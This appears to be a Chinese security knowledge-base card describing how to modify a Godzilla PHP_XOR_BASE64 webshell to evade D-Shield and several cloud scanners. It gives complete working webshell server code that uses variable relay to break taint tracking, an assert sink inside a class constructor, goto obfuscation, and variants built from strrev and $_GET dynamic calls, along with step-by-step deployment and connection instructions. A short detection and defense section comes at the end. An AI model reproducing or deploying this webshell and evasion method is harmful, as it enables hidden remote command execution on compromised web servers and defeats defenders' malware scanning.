---
id: web-php-rce-godzilla-xor-base64-multiversion-scanner-bypass
title: 哥斯拉 PHP_XOR_BASE64 马多版本兼容魔改：类封装 + 关键变量中转打断 D盾 追踪 + goto 整文件混淆，过阿里/D盾/百度/长亭/河马
type: scenario
domain: web
path: web/php/rce
technique: godzilla-xor-base64-multiversion-obfuscation
aliases:
- 哥斯拉免杀
- Godzilla 魔改
- PHP_XOR_BASE64 改写
- D盾变量追踪绕过
- assert 变量中转免杀
- goto 混淆 webshell
tags:
- php
- godzilla
- webshell
- av-evasion
- obfuscation
- d-shield
- goto
- assert
- xor-base64
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V822
  verified_at: '2026-11-15T15:57:03+08:00'
  notes: 已对照原文与 19 张图核对：原版/改名版 D盾 告警（yben.php Eval 参数 encode([],0192023a7bbd7325)；shell\test.php assert 参数 $app->yh([$kk],substr(md5(admin123),0,16))）、$uu=$payl 断链、class MOL assert 噪声、strrev/get 变体、phpen.cn goto 混淆与连接成功截图均一致；已修正卡内 D盾 告警文件名/参数错位（staging 与 knowledge 同步）。phpstudy PHP 5.2-7.4 环境；无 CVE，affected_versions 未填
---

## 一句话结论

把哥斯拉（Godzilla）用 `PhpDynamicPayload + PHP_XOR_BASE64` 生成的 PHP 马做三层改写：类封装并打散变量名/字符串、key 改为 `substr(md5(...),0,16)` 动态推导、以及在从 `$_SESSION` 派生出的 payload 变量与 `assert` sink 之间插入一句无意义的中转赋值（如 `$uu=$payl;` 后 `assert($uu);`），即可打断 D盾 的变量传递/污点追踪，再套 `class MOL { __construct }` 与 `/*注释*/` 噪声，最后用 goto 混淆器整文件改写；在 PHP 5.2-7.4 下都能被哥斯拉客户端正常连接，且原文实测通过阿里云、D盾、百度、长亭、河马检测。

## 原理

- **检测点在变量流而不是关键字**：原文先用 D盾 扫描原版哥斯拉马（`desktop\yben.php`，874 字节），报 `(内嵌)Eval后门`，参数指向 `encode($_SESSION[$payloadName], "0192023a7bbd7325")`；把 encode 改类、变量改名、key 动态推导后（`www\shell\test.php`，1068 字节）仍报 `(内嵌)assert后门`，参数指向 `$app->yh($_SESSION[$kk], substr(md5("admin123"),0,16))`，说明检测沿变量传递链一路走到 assert sink；单纯改函数名、变量名、加注释都告警依旧。
- **关键绕过：打断污点传递链**：在计算完成后的 payload 与 sink 之间插入一句无实际语义的变量复制 `$uu = $payl;`，再 `assert($uu);`。D盾 不再报 assert 后门——原文称这短短一句是最简单且 PHP 5.2-7.4 全兼容的过法（把直接“可控变量 → assert”的链拆成两段，静态追踪无法继续关联）。
- **类封装 + sink 噪声**：把 `encode()` 改成 `class aly { public function yh($xc,$app){...} }`，循环内加入无用的 `$bc=md5($xc);` 干扰；最终 sink 放进 `class MOL { public function __construct($p) { $qq=null; $dd=null; assert($qq./*xxx*/$p./*ssss*/$dd); } }`，用 `@new MOL($uu);` 触发。`/*xxx*/` 注释充当空白/分词噪声，`$qq`/`$dd` 为 null 不影响 `assert(字符串)` 的求值。
- **保持哥斯拉协议兼容**：加密逻辑仍是 `$xc[$a] = $xc[$a] ^ $app[$a+1&15]`，key 由 `$key='0192023a7bbd7325'` 改为 `substr(md5('admin123'),0,16)`（与客户端 `md5(rawKey)[:16]` 的推导一致），`$payloadName` 改为 `$p.'load'`、`getBasicsInfo` 改为 `'getBas'.'icsInfo'`，`$_SESSION` 暂存 payload 的两阶段逻辑不变，因此 `PhpDynamicPayload + PHP_XOR_BASE64` 客户端仍能正常连接。
- **整文件 goto 混淆**：把改好的马交给在线 goto 混淆器（原文用 phpen.cn 的 goto 加密），控制流被拆成大量标签与 `goto`、字符串改成 `\x` 十六进制拼接，语义保持；原文实测上传扫描结果为 WHITE/正常，哥斯拉连接成功。由于 goto 在 PHP 5.3+ 可用而原文用 5.2 也测试通过（其余语法兼容），覆盖 PHP 5.2-7.4。
- **为何不是“改得越多越好”**：原文强调过度改动有时适得其反；真正起作用的是变量中转断链 + 类/注释 sink 噪声 + 整体混淆，其余改名只是辅助。

## 触发条件

- 已有 PHP 文件写入/上传点，可把 webshell 落到目标 Web 目录。
- 目标 PHP 版本在 5.2-7.4，且 `assert()` 仍按字符串求值执行（PHP 8 起不再执行字符串；PHP 7 若 `zend.assertions=-1` 则 assert 语句不生效，需要改用 eval/回调等 sink）。
- 目标使用的静态查杀以 D盾/阿里云/百度/长亭/河马一类规则为主；运行时 RASP/内存马检测不在本手法覆盖范围。
- 攻击者持有哥斯拉客户端，加密器选 `PHP_XOR_BASE64`、有效载荷 `PhpDynamicPayload`，密码/密钥与服务端一致。

## 利用步骤

1. 用哥斯拉生成原版马（密码 `admin`、密钥 `admin123`、加密器 `PHP_XOR_BASE64`），用 D盾 扫描原版（报 `(内嵌)Eval后门`，参数指向 `encode($_SESSION[$payloadName], "0192023a7bbd7325")`）；按步骤 2 的改名重写后仍会报 `(内嵌)assert后门`（参数指向 `$app->yh($_SESSION[$kk], substr(md5("admin123"),0,16))`）。
2. 按原文改写：`encode` 改为 `class aly->yh`；`$key` 替换为 `substr(md5('admin123'),0,16)`；`$payloadName`/`getBasicsInfo` 用点号拼接；能改的变量名改掉，并加入无用的 `md5` 计算。
3. 在 payload 与 sink 之间加入 `$uu=$payl;`，sink 改为 `class MOL` 构造器内的 `assert($qq./*xxx*/$p./*ssss*/$dd)`，通过 `@new MOL($uu);` 调用。此时 D盾 扫描应为空。
4. 把文件提交 goto 混淆器（如 phpen.cn 的 goto 加密）生成整文件混淆版；上传后多个扫描平台应显示正常/WHITE。
5. 用哥斯拉客户端 `PhpDynamicPayload + PHP_XOR_BASE64`、`admin/admin123` 连接混淆后的马，测试连接成功后可执行命令（原文在 phpstudy2018、PHP 5.2-7.4 各版本验证）。
6. 注意每改一版都回归连接测试，避免过度改动破坏 `$_SESSION` 两阶段协议。

## PoC

D盾 告警的数据流（原文截图，原版与改名后版本分别命中）：

```text
desktop\yben.php     (内嵌)Eval后门   {参数: encode($_SESSION[$payloadName], "0192023a7bbd7325")}
www\shell\test.php   (内嵌)assert后门 {参数: $app->yh($_SESSION[$kk], substr(md5("admin123"),0,16))}
```

改写后的服务端核心（省略其余与哥斯拉一致的 session/echo 骨架）：

```php
<?php
@session_start(); @set_time_limit(0); @error_reporting(0);

class aly{
    public function yh($xc,$app) {
        for($a=0;$a<strlen($xc);$a++) {
            $m = $app[$a+1&15];
            $xc[$a] = $xc[$a]^$m;
        }
        $bc=md5($xc);              // 无实际作用，干扰静态分析
        return $xc;
    }
}
$cmd='getBas'.'icsInfo';
$pass='admin';
$p='pay';
$key=substr(md5('admin123'),0,16);
$kk=$p.'load';
if (isset($_POST[$pass])){
    $app = new aly;
    $data=$app->yh(base64_decode($_POST[$pass]),substr(md5('admin123'),0,16));
    if (isset($_SESSION[$kk])){
        $xx=$app->yh($_SESSION[$kk],substr(md5('admin123'),0,16));
        $payl=$xx;
        if (strpos($payl,$cmd)===0){
            $payl=$app->yh($payl,substr(md5('admin123'),0,16));
        }
        $uu=$payl;             // 关键：打断“可控变量 → assert”污点链
        class MOL{
            public function __construct($p) {
                $qq=null; $dd=null;
                assert($qq./*xxx*/$p./*ssss*/$dd);
            }
        }
        @new MOL($uu);
        print substr(md5($pass.substr(md5('admin123'),0,16)),0,16);
        print base64_encode($app->yh(@run($data),substr(md5('admin123'),0,16)));
        print substr(md5($pass.substr(md5('admin123'),0,16)),16);
    }else{
        if (strpos($data,$cmd)!==0){
            $_SESSION[$kk]=$app->yh($data,substr(md5('admin123'),0,16));
        }
    }
}
```

goto 混淆后的片段形式（在线混淆器输出，语义等价）：

```php
goto IUNnc; XwEH4: $app = new aly(); goto nsf5Z; ...
C6KW9: $cmd = "\x67\145\x74\102\141\x73" . "\151\x63\x73\x49\x6e\x66\157"; goto EwLvZ;
...
```

成功标志：D盾/阿里云/百度/长亭/河马扫描正常或 WHITE，哥斯拉客户端用同一密码/密钥/加密器连接成功并可执行命令（原文在 PHP 5.2-7.4 环境验证）。

## 变体与关联

- 变体（PHP 7.0.9）：`strrev('tressa')($payl)` 用反转字符串拼出 `assert` 调用，原文仅在该版本验证可过 D盾；不兼容全版本，作为备选。
- 变体（PHP 5.2-7.0.9）：改用 GET 传递，`$_GET['x']($payl);` 动态函数调用 assert，同样可过 D盾 等检测。
- 变体（混淆器）：phpen.cn 的 goto 加密之外，也可用 mzphp 简单变种等整文件混淆；核心仍是保留 session 两阶段协议语义。
- 关联：[[web-php-rce-godzilla-default-php-xor-base64-encoder-defender-bypass]]（默认 PHP_XOR_BASE64 马对 Windows Defender 的静态/动态效果，检测目标不同）；[[web-php-rce-godzilla-aes-session-webshell-disguise]]（会话+AES 的另一种魔改）；[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]（函数名分片重建 + 冷门回调 sink + goto 拆分控制流的通用免杀思路）；[[web-php-rce-class-array-map-assert-webshell]]（类封装 + array_map(assert) 的同类 sink 包装）。
- 边界：PHP 8 的 assert 不再执行字符串；PHP 7 生产配置 `zend.assertions=-1` 时 assert 被禁用；目标若做运行时 RASP/内存检测或人工审计 goto 混淆代码，本手法效果有限；改得过多可能破坏哥斯拉协议导致连接失败。

## 检测与防御

- 检测：静态扫描之外，重点看 PHP 文件中的变量中转模式（`$x=$y;` 紧接着 `assert($x)`/`$x(...)`）、类构造器内的 assert/eval、`/*注释*/` 夹在拼接表达式中的写法、整文件 goto 标签群；结合文件完整性/新增文件监控。
- 检测：会话型哥斯拉特征——`session_start()` + XOR 循环 + `substr(md5(...),0,16)` key + `getBasicsInfo` 分片；WAF/流量侧按哥斯拉 PHP_XOR_BASE64 流量解密规则识别（参见库内哥斯拉流量分析卡）。
- 防御：生产环境设置 `zend.assertions=-1` 并尽量升级 PHP 8；Web 目录只读/最小写权限；`disable_functions` 关闭 system/exec 等；部署网络层与主机层 webshell 查杀并定期做源码基线 diff；对上传点做白名单与内容检测。
- 运营：发现 goto 混淆的 PHP 文件、近期修改时间被伪造的隐藏文件时按应急流程隔离取证。
